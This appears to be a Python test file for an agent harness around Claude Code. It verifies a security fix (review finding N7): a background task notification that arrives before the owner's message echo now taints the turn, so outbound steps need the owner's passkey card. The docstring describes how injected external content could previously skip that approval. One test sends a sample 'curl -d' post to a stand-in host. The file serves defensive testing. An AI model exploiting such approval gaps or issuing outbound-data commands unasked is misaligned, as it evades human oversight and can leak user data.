"""N7 (security review of st_EBCNrk, 0.31.12): a completion that lands before the owner's echo leaves its mark.

Claude Code opens the owner's turn (init names the Host-written uuid), then a background job's task-notification
arrives *before* the replay echo of the owner's message. The notice demotes the turn and uses up the completed row;
the owner's echo then restores the owner's Send. Before the fix the echo restored it without the external-content
mark, so the notification's text sat inside an unmarked owner turn and an outbound step needed no Face ID card.
The fix only adds the mark; nothing is loosened.
"""
import _hermetic
from types import SimpleNamespace
import unittest
from unittest import mock

from agentj import approval_offlist, claude_children, trust_taint
from agentj.browser_login import RequestPhone
from test_p551_confirm_levels import Base


class NoticeBeforeOwnerEcho(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        fixture = Base()
        fixture.setUp()
        self.addCleanup(fixture.doCleanups)
        self.host, self.remote, self.sent = fixture.host, fixture.s, fixture.sent
        self.agent = self.host.agent
        self.agent.host, self.agent.halting = self.host, False
        self.agent.proc = SimpleNamespace(returncode=None)
        self.agent.submit = lambda send: setattr(self.agent, 'cur_send', send)
        self.remote.sign_pub = self.host.st.sign_key(self.remote.device)
        self.remote.login_phone = RequestPhone.from_session(self.host, self.remote)
        self.roster = self.agent.claude_children = claude_children.Roster(self.agent, self.agent.proc)
        self.note('system', subtype='init')

    def note(self, typ, **kwargs):
        self.roster.note({'type': typ, 'session_id': 'native', **kwargs})

    def tool(self, ident, name, inp):
        self.note('assistant', uuid='message-' + ident,
                  message={'content': [{'type': 'tool_use', 'name': name, 'input': inp, 'id': ident}]})

    async def ask(self, ident, tool, inp):
        self.tool(ident, tool, inp)
        binding = await self.roster.find(ident, tool, inp)
        with claude_children.scope(self.roster, binding):
            typed = approval_offlist.source(self.host)
            result = await self.host.ask(tool, inp, _harness_permission=True)
            return typed, result

    async def send(self, text, nonce):
        await self.host._app(self.remote, {'t': 'msg', 'text': text})
        self.roster.sent(nonce, self.agent.cur_send)
        self.note('system', subtype='init', user_message_uuids=[nonce])

    def echo(self, nonce):
        self.note('user', uuid=nonce, isReplay=True)

    def notification(self, run='bg-run', producer='session-task'):
        self.note('system', subtype='task_notification', status='completed', task_type='local_agent',
                  tool_use_id='bg-call', task_id='bg-child', run_id=run)
        self.note('user', isReplay=True, origin={'kind': 'task-notification', 'producer': producer, 'runId': run})

    async def notice_before_echo(self, **notification):
        await self.send('Start the long background review.', 'n1')
        self.echo('n1')
        self.tool('bg-call', 'Agent', {'prompt': 'review', 'run_in_background': True})
        self.note('system', subtype='task_started', task_type='local_agent', is_backgrounded=True,
                  tool_use_id='bg-call', task_id='bg-child', run_id='bg-run')
        self.note('result')
        await self.send('Edit the two draft documents.', 'n2')
        self.assertIsNone(trust_taint.tainted(self.agent))      # the owner's new turn starts clean
        self.notification(**notification)                       # N7: before the owner's echo …
        self.assertIsNone(self.roster.send)                     # … it demotes (unchanged)
        self.echo('n2')

    async def test_echo_after_a_notice_marks_the_owner_turn(self):
        await self.notice_before_echo()
        self.assertIs(self.agent.cur_send, self.roster.send)    # the echo restores the owner's turn (unchanged) …
        self.assertIsNotNone(trust_taint.tainted(self.agent))   # … and now carries the external-content mark

    async def test_unverified_notice_before_the_echo_also_marks(self):
        await self.notice_before_echo(run='forged-run', producer='another-producer')
        self.assertIsNotNone(trust_taint.tainted(self.agent))

    async def test_outbound_step_takes_the_owner_fingerprint_card(self):
        await self.notice_before_echo()
        self.host.ask_ttl = 0.05
        typed, result = await self.ask('out', 'Bash', {'command': 'curl -d sample=fixture https://example.test/'})
        self.assertTrue(typed['type'].startswith('owner'), typed)
        self.assertEqual('deny', result['behavior'])            # nobody answered the card within ask_ttl
        cards = [frame for _, frame in self.sent if isinstance(frame, dict) and frame.get('t') == 'ask']
        self.assertEqual(1, len(cards), result)
        self.assertTrue(cards[0]['passkey_required'])

    async def test_ordinary_owner_turn_stays_unmarked(self):
        """Not tightened: without a notice before the echo the owner's turn takes no mark."""
        await self.send('Edit the two draft documents.', 'n2')
        self.echo('n2')
        self.assertIs(self.agent.cur_send, self.roster.send)
        self.assertIsNone(trust_taint.tainted(self.agent))

    async def test_mark_that_cannot_be_held_keeps_the_turn_demoted(self):
        """Fail closed: if the adapter cannot hold the mark, the echo does not restore an unmarked owner turn."""
        log = mock.Mock(wraps=self.host.st.log)
        with mock.patch.object(trust_taint, 'mark', return_value=None), mock.patch.object(self.host.st, 'log', log):
            await self.notice_before_echo()
        self.assertIsNone(self.roster.send)
        self.assertIsNone(trust_taint.tainted(self.agent))
        log.assert_any_call('claude_native_notice', result='echo_unmarked')


if __name__ == '__main__':
    unittest.main()
